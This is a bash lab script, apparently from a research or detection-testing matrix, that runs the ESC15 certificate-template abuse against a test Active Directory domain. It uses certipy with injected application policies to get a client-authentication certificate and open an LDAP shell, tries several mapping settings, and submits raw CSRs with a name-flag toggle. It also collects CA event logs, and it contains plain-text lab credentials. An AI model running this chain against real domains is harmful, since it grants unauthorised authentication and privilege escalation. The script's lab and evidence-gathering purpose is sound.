#!/usr/bin/env bash
# 4bc/37-esc15.sh - row 37, stages A and B.
# A: template "before" state, Certipy attribute path, LDAPS at CMM 0x18/0x4/0x1F,
#    successful 4886 capture.
# B: raw CSR (unchanged PKCS#10) with EnrolleeSuppliesSubject off (Q27),
#    submitted with certreq on DC01, then the ESS-on control.
set -uo pipefail
cd "$(dirname "$0")"
source ./lib.sh
OUT="$EVID/37-esc15"; mkdir -p "$OUT"
guard_branch esc-full "$DC01_NAME"
push "$DC01_NAME" "$LAB/ps/W3F-02-dc01-esc15-nameflag.ps1"

log "template before state (name flag, Application Policy list)"
gc "$DC01_NAME" 120000 -Command "
\$config=(Get-ADRootDSE).ConfigurationNamingContext
\$dn=\"CN=ESC15-V1ESS,CN=Certificate Templates,CN=Public Key Services,CN=Services,\$config\"
\$t=Get-ADObject \$dn -Properties msPKI-Certificate-Name-Flag,msPKI-Enrollment-Flag,msPKI-Template-Schema-Version,pKIExtendedKeyUsage,msPKI-Certificate-Application-Policy,msPKI-Certificate-Policy
'nameFlag=' + \$t.'msPKI-Certificate-Name-Flag'
'enrollFlag=' + \$t.'msPKI-Enrollment-Flag'
'schema=' + \$t.'msPKI-Template-Schema-Version'
'EKU=' + (\$t.pKIExtendedKeyUsage -join ',')
'appPolicy=' + (\$t.'msPKI-Certificate-Application-Policy' -join ',')
'certPolicy=' + (\$t.'msPKI-Certificate-Policy' -join ',')
" | tee "$OUT/template-before.txt"

log "attribute path: certipy req -application-policies 1.3.6.1.5.5.7.3.2"
kali "cd /tmp/r3/4bc && rm -f e15attr*; timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template ESC15-V1ESS -application-policies 1.3.6.1.5.5.7.3.2 -out e15attr > e15attr-req.txt 2>&1; echo RC=\$? >> e15attr-req.txt; grep -a 'Request ID\|Got certificate\|error\|Error' e15attr-req.txt; \
 certipy cert -pfx e15attr.pfx -nokey -out e15attr.pem >/dev/null 2>&1; openssl x509 -in e15attr.pem -text -noout > e15attr-cert.txt 2>&1; grep -aA2 'Application Policies\|1.3.6.1.4.1.311.21.10' e15attr-cert.txt | head -8"
pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1

log "LDAPS with the attribute-path certificate at SCBE=2, three CMMs"
run_bind() {
  local cmm="$1" lbl="$2"
  set_dc 2 "$cmm" "37-$lbl" >/dev/null 2>&1
  kali "cd /tmp/r3/4bc && rm -f e15.ccache; printf 'whoami\n' | KRB5CCNAME=/tmp/r3/4bc/e15.ccache timeout 120 certipy auth -pfx e15attr.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > bind-$lbl.txt 2>&1; echo RC=\$? >> bind-$lbl.txt"
  pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
  printf '%-12s %s\n' "$lbl" "$(grep -aE 'Authenticated to|did not return an identity|error|Error|RC=' "$OUT/kali/bind-$lbl.txt" | tr '\n' ' ' | cut -c1-140)"
}
run_bind 0x18 cmm18
run_bind 0x4 cmm4
run_bind 0x1F cmm1f
set_dc 2 0x18 "37-restore" >/dev/null 2>&1
grep -a "after_scbe\|after_cmm" "$OUT/state-dc-37-restore.txt" 2>/dev/null

log "CA 4886 for the successful attribute-path request"
gc "$CA01_NAME" 200000 -Command "
\$ids=@(4886,4887,5058,5061)
\$s=(Get-Date).AddMinutes(-15); \$e=(Get-Date).AddMinutes(1)
\$out='C:\lab\export\4bc-ca-esc15.xml'
'<events>' | Set-Content \$out -Encoding UTF8
foreach(\$id in \$ids){ try{ \$ev=@(Get-WinEvent -FilterHashtable @{LogName='Security';Id=\$id;StartTime=\$s;EndTime=\$e} -ErrorAction Stop); foreach(\$x in \$ev){ \$x.ToXml() | Add-Content \$out -Encoding UTF8 } }catch{} }
'</events>' | Add-Content \$out -Encoding UTF8
'WROTE ' + \$out
(Get-Content \$out | Select-String -Pattern 'RequestId|ApplicationPolicies' | Select-Object -First 6 | ForEach-Object { \$_.Line.Substring(0,[Math]::Min(160,\$_.Line.Length)) })
" | tee "$OUT/ca-events-note.txt" | tail -8
pull "$CA01_NAME" 'C:\lab\export\4bc-ca-esc15.xml' "$OUT/ca-events-esc15.xml"

log "stage B: raw CSR, ESS off"
B64=$(base64 -w0 "$LAB/4bc/esc15.cnf")
kali "cd /tmp/r3/4bc && echo $B64 | base64 -d > esc15.cnf && openssl req -new -newkey rsa:2048 -nodes -keyout e15raw.key -out e15raw.req -config esc15.cnf >/dev/null 2>&1 && openssl req -in e15raw.req -outform DER -out e15raw.der && openssl req -in e15raw.req -text -noout | grep -aA3 '1.3.6.1.4.1.311.21.10'"
pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
cp "$OUT/kali/e15raw.der" "$LAB/staging/e15raw.der" 2>/dev/null || true
push "$DC01_NAME" "$LAB/4bc/../staging/e15raw.der"
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\W3F-02-dc01-esc15-nameflag.ps1' -Action noess" | tee "$OUT/nameflag-noess.txt" | tail -3
gc "$DC01_NAME" 200000 -Command "certreq -submit -f -config 'CA01.lab.local\LAB-CA01-CA' 'C:\lab\e15raw.der' 'C:\lab\e15noess.cer'; 'CERTREQ_RC=' + \$LASTEXITCODE" | tee "$OUT/rawcsr-noess.txt" | tail -8
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\W3F-02-dc01-esc15-nameflag.ps1' -Action ess" | tee "$OUT/nameflag-ess.txt" | tail -3
gc "$DC01_NAME" 200000 -Command "certreq -submit -f -config 'CA01.lab.local\LAB-CA01-CA' 'C:\lab\e15raw.der' 'C:\lab\e15ess.cer'; 'CERTREQ_RC=' + \$LASTEXITCODE" | tee "$OUT/rawcsr-ess.txt" | tail -8
log "ROW37_AB_DONE"
